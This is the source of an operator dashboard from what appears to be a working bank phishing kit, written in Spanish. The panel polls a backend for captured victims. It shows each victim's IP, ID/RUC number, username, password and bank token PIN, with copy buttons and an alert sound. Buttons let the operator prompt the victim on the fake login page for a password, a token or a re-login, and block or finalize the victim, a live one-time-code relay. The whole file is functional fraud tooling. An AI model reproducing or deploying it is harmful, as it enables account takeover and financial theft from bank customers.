<?php
require __DIR__ . '/guard.php';
exigir();
?>
<!DOCTYPE html><html lang="es"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Panel de Administración - Capturas</title>
<style>
:root{--bg:#f1f5f9;--surface:#fff;--muted:#f8fafc;--bd:#cbd5e1;--bd2:#94a3b8;--tx:#0f172a;--tx2:#475569;--tx3:#64748b;--ok:#16a34a;--dan:#dc2626}
*{box-sizing:border-box;margin:0;padding:0;border-radius:0!important;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif}
body{background:var(--bg);color:var(--tx);min-height:100vh;padding:24px}
.container{max-width:1100px;margin:0 auto}
header{background:var(--surface);border:1px solid var(--bd);padding:18px 24px;display:flex;flex-wrap:wrap;justify-content:space-between;align-items:center;margin-bottom:20px;gap:16px}
.header-title{display:flex;align-items:center;gap:14px}
.logo-box{width:44px;height:44px;background:#2563eb;color:#fff;display:flex;align-items:center;justify-content:center}
.logo-box svg{width:24px;height:24px}
h1{font-size:20px;font-weight:700}
.header-subtitle{font-size:13px;color:var(--tx2);margin-top:2px}
.header-actions{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.badge-counter{background:var(--muted);border:1px solid var(--bd);padding:8px 12px;font-size:13px;font-weight:600;display:flex;align-items:center;gap:8px;color:var(--tx2)}
.live{width:8px;height:8px;background:var(--ok);display:inline-block}
.btn-header{padding:8px 14px;font-size:13px;font-weight:600;border:1px solid var(--bd);background:var(--surface);color:var(--tx);cursor:pointer;display:flex;align-items:center;gap:6px}
.btn-header:hover{background:#f1f5f9;border-color:var(--bd2)}
.btn-header.danger{color:var(--dan);border-color:#fca5a5}
.btn-header.danger:hover{background:#fee2e2}
.cards-list{display:flex;flex-direction:column;gap:18px}
.arrival-card{background:var(--surface);border:1px solid var(--bd);border-left:6px solid var(--bd);box-shadow:0 1px 3px rgba(0,0,0,.05)}
.arrival-card.persona{border-left-color:#2fa84f}
.arrival-card.empresa{border-left-color:#ec7000}
.card-header{background:var(--muted);border-bottom:1px solid var(--bd);padding:12px 18px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px}
.card-header-left{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.idx{background:#0f172a;color:#fff;font-weight:700;font-size:12px;padding:4px 8px;text-transform:uppercase}
.hora{font-size:12px;color:var(--tx2);font-weight:500}
.ipbox{font-size:12px;background:#fff;border:1px solid var(--bd);color:var(--tx3);padding:3px 6px;font-family:monospace}
.per{font-size:11px;font-weight:700;padding:3px 8px;border:1px solid;text-transform:uppercase}
.per.persona{background:#ecfdf5;color:#059669;border-color:#a7f3d0}
.per.empresa{background:#fff7ed;color:#c2410c;border-color:#fed7aa}
.status-badge{font-size:11px;font-weight:700;padding:4px 10px;border:1px solid;text-transform:uppercase;display:inline-block}
.status-badge.esperando{background:#fffbeb;color:#b45309;border-color:#fde68a}
.status-badge.bloqueado{background:#fee2e2;color:#dc2626;border-color:#fca5a5}
.status-badge.pedir_code{background:#f0f9ff;color:#0284c7;border-color:#bae6fd}
.status-badge.relogin{background:#eff6ff;color:#1d4ed8;border-color:#bfdbfe}
.status-badge.finalizar{background:#f0fdf4;color:#15803d;border-color:#bbf7d0}
.card-body{padding:18px;display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:14px}
.data-box{background:var(--muted);border:1px solid var(--bd);padding:12px 14px}
.data-label{font-size:11px;font-weight:700;text-transform:uppercase;color:var(--tx3);margin-bottom:6px;display:flex;justify-content:space-between;align-items:center}
.data-value{font-size:15px;font-weight:600;word-break:break-all;user-select:all;display:flex;justify-content:space-between;gap:8px}
.code{font-family:monospace;font-size:19px;color:#0369a1;letter-spacing:2px;font-weight:700}
.copy-btn{background:transparent;border:1px solid transparent;color:var(--tx3);cursor:pointer;padding:3px 5px;font-size:11px}
.copy-btn:hover{color:#0f172a;border-color:var(--bd);background:#fff}
.card-footer{background:var(--muted);border-top:1px solid var(--bd);padding:12px 18px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px}
.actions-group{display:flex;align-items:center;gap:10px;flex-wrap:wrap}
.btn-a{border:1px solid;padding:9px 16px;font-size:13px;font-weight:600;cursor:pointer;color:#fff}
.bcode{background:#0284c7;border-color:#0369a1}.bcode:hover{background:#0369a1}
.brel{background:#2563eb;border-color:#1d4ed8}.brel:hover{background:#1d4ed8}
.bfin{background:#16a34a;border-color:#15803d}.bfin:hover{background:#15803d}
.bblk{background:#dc2626;border-color:#b91c1c}.bblk:hover{background:#b91c1c}
.bunb{background:#475569;border-color:#334155}.bunb:hover{background:#475569}
.bdel{background:#fff;color:var(--dan);border:1px solid #fca5a5;padding:8px 12px;font-size:12px;font-weight:600;cursor:pointer}
.bdel:hover{background:#fee2e2}
.empty{background:#fff;border:1px dashed var(--bd);padding:60px 20px;text-align:center;color:var(--tx2)}
.empty h3{font-size:16px;color:var(--tx);margin-bottom:6px}
.empty p{font-size:13px;color:var(--tx3)}
.toast{position:fixed;bottom:20px;right:20px;background:#0f172a;color:#fff;border:1px solid #334155;padding:10px 18px;font-size:13px;display:none;z-index:1000}
header{background:#FF6200!important;border-color:#FF6200!important}
h1,.header-subtitle{color:#fff!important}
.logo-box{background:#fff!important;color:#FF6200!important}
.badge-counter{background:rgba(255,255,255,.15)!important;border-color:rgba(255,255,255,.45)!important;color:#fff!important}
.badge-counter strong{color:#fff!important}
.btn-header{background:transparent!important;color:#fff!important;border-color:rgba(255,255,255,.55)!important}
.btn-header:hover{background:rgba(255,255,255,.15)!important}
.btn-header.danger{color:#fff!important;border-color:#fff!important;background:#d92b2b!important}
.idx{background:#0A1D4E}
.bcode{background:#FF6200;border-color:#e05500}
.brel{background:#0A1D4E;border-color:#0A1D4E}
body{background:#F1F2F4}
</style></head><body>
<div class="container"><header>
<div class="header-title"><div class="logo-box"><svg fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M9 17V7m0 10a2 2 0 01-2 2H5a2 2 0 01-2-2V7a2 2 0 012-2h2a2 2 0 012 2m0 10a2 2 0 002 2h2a2 2 0 002-2M9 7a2 2 0 012-2h2a2 2 0 012 2m0 10V7m0 10a2 2 0 002 2h2a2 2 0 002-2V7a2 2 0 00-2-2h-2a2 2 0 00-2 2"/></svg></div>
<div><h1>Panel de Administración</h1><div class="header-subtitle">Monitoreo de llegadas y control de acciones</div></div></div>
<div class="header-actions">
<div class="badge-counter"><span class="live"></span><span>En Vivo</span><strong id="counter" style="color:#0f172a">0 llegadas</strong></div>
<button class="btn-header" id="sndBtn"><span id="sndTxt">Sonido Activo</span></button>
<a href="banca.html" target="_blank" class="btn-header" style="text-decoration:none">Abrir Login</a>
<button class="btn-header danger" id="clearBtn">Limpiar Todo</button><a href="panel?logout=1" class="btn-header" style="text-decoration:none">Salir</a>
</div></header>
<main id="cards" class="cards-list"><div class="empty"><h3>Sin llegadas registradas</h3><p>Las capturas aparecerán aquí automáticamente.</p></div></main>
</div>
<div id="toast" class="toast"><span id="toastTxt"></span></div>
<script>
var K='<?= htmlspecialchars($_GET['k'] ?? '') ?>';
var lastIds=new Set(),codes=new Map(),snd=true,first=true,hash="",ac=null;
function initA(){if(!ac){try{ac=new (window.AudioContext||window.webkitAudioContext)()}catch(e){}}if(ac&&ac.state==='suspended')ac.resume()}
document.addEventListener('click',initA,{once:true});
function bip(){if(!snd)return;try{initA();var n=ac.currentTime,o=ac.createOscillator(),g=ac.createGain();o.type='sine';o.frequency.setValueAtTime(659.25,n);g.gain.setValueAtTime(.2,n);g.gain.exponentialRampToValueAtTime(.01,n+.18);o.connect(g);g.connect(ac.destination);o.start(n);o.stop(n+.18);var o2=ac.createOscillator(),g2=ac.createGain();o2.type='sine';o2.frequency.setValueAtTime(880,n+.12);g2.gain.setValueAtTime(.25,n+.12);g2.gain.exponentialRampToValueAtTime(.01,n+.35);o2.connect(g2);g2.connect(ac.destination);o2.start(n+.12);o2.stop(n+.35)}catch(e){}}
function toast(m){var t=document.getElementById('toast');document.getElementById('toastTxt').textContent=m;t.style.display='flex';setTimeout(function(){t.style.display='none'},2500)}
function copia(v,l){navigator.clipboard.writeText(v||'').then(function(){toast('Copiado '+l)}).catch(function(){toast('Error al copiar')})}
function esc(s){return s?String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#039;'):''}
async function trae(){try{var r=await fetch('api.php?acc=get_submissions&k='+encodeURIComponent(K)+'&t='+Date.now());var j=await r.json();if(j.ok){pinta(j.filas||[])}}catch(e){}}
function pinta(items){var c=document.getElementById('cards'),nuevo=false,cur=new Set();
items.forEach(function(it){var id=parseInt(it.id);cur.add(id);var prev=codes.get(id);if(!first){if(!lastIds.has(id))nuevo=true;else if(it.token&&it.token!==prev)nuevo=true}if(it.token)codes.set(id,it.token);if(it.estado==='pedir_code')codes.delete(id)});
document.getElementById('counter').textContent=items.length+' llegada'+(items.length===1?'':'s');
if(nuevo){bip();toast('Â¡Nuevos datos recibidos!')}
lastIds=cur;first=false;
var h=JSON.stringify(items);if(h===hash)return;hash=h;
if(!items.length){c.innerHTML='<div class="empty"><h3>Sin llegadas registradas</h3><p>Las capturas aparecerán aquí automáticamente.</p></div>';return}
var out='';
items.forEach(function(it){var id=parseInt(it.id),per=it.perfil==='empresa'?'empresa':'persona',bl=(it.estado==='bloqueado'||it.bloqueado==1);
var u=it.usuario?esc(it.usuario):'<em style="color:#94a3b8">(Pendiente...)</em>';
var p=it.clave?esc(it.clave):'<em style="color:#94a3b8">(Paso 2 pendiente...)</em>';
var t=it.token?esc(it.token):'<span style="color:#94a3b8;font-weight:400">(PIN pendiente...)</span>';
var st=bl?'bloqueado':(it.estado||'esperando');
out+='<div class="arrival-card '+per+'"><div class="card-header"><div class="card-header-left"><span class="idx"># '+id+'</span><span class="hora">'+esc(it.creado||'')+'</span><span class="ipbox">IP: '+esc(it.ip||'')+'</span><span class="per '+per+'">'+per+'</span></div><span class="status-badge '+st+'">'+st.replace('_',' ')+'</span></div>';
out+='<div class="card-body">';
out+='<div class="data-box"><div class="data-label"><span>Documento / RUC</span><button class="copy-btn" onclick="copia(\''+esc(it.documento)+'\',\'Documento\')">Copiar</button></div><div class="data-value">'+esc(it.documento)+'</div></div>';
out+='<div class="data-box"><div class="data-label"><span>Usuario / Cuenta</span><button class="copy-btn" onclick="copia(\''+esc(it.usuario)+'\',\'Usuario\')">Copiar</button></div><div class="data-value">'+u+'</div></div>';
out+='<div class="data-box" style="border-color:#7dd3fc;background:#f0f9ff"><div class="data-label" style="color:#0369a1"><span>Token iToken</span><button class="copy-btn" onclick="copia(\''+esc(it.token)+'\',\'PIN\')">Copiar</button></div><div class="data-value code">'+t+'</div></div>';
out+='<div class="data-box"><div class="data-label"><span>Clave (paso 2)</span></div><div class="data-value">'+p+'</div></div>';
out+='</div><div class="card-footer"><div class="actions-group">';
out+='<button class="btn-a bcode" onclick="accion('+id+',\'pedir_clave\')">Pedir clave</button><button class="btn-a bcode" onclick="accion('+id+',\'pedir_code\')">Pedir token</button>';
out+='<button class="btn-a brel" onclick="accion('+id+',\'relogin\')">Re-Login</button>';
out+='<button class="btn-a bfin" onclick="accion('+id+',\'finalizar\')">Finalizar</button>';
out+= bl?'<button class="btn-a bunb" onclick="desbloquea('+id+')">Desbloquear</button>':'<button class="btn-a bblk" onclick="accion('+id+',\'bloqueado\')">Bloquear</button>';
out+='</div><button class="bdel" onclick="borra('+id+')">Eliminar</button></div></div>';
});
c.innerHTML=out}
async function accion(id,st){try{var r=await fetch('api.php?acc=update_status&k='+encodeURIComponent(K),{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:id,status:st})});var j=await r.json();if(j.ok){toast('Estado: '+st);hash='';trae()}else toast('Error')}catch(e){toast('Error de conexión')}}
async function desbloquea(id){if(!confirm('Â¿Desbloquear esta llegada?'))return;try{await fetch('api.php?acc=unblock&k='+encodeURIComponent(K),{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:id})});hash='';trae();toast('Desbloqueado')}catch(e){}}
async function borra(id){if(!confirm('Â¿Eliminar la llegada #'+id+'?'))return;try{await fetch('api.php?acc=delete&k='+encodeURIComponent(K),{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:id})});lastIds.delete(id);hash='';trae();toast('Eliminada')}catch(e){}}
document.getElementById('clearBtn').onclick=async function(){if(!confirm('Â¿Eliminar todos los registros?'))return;try{await fetch('api.php?acc=clear_all&k='+encodeURIComponent(K),{method:'POST'});lastIds.clear();hash='';trae();toast('Todo eliminado')}catch(e){}};
document.getElementById('sndBtn').onclick=function(){snd=!snd;document.getElementById('sndTxt').textContent=snd?'Sonido Activo':'Sonido Desactivado'};
trae();setInterval(trae,1500);
</script><script src="js/protege.js"></script></body></html>
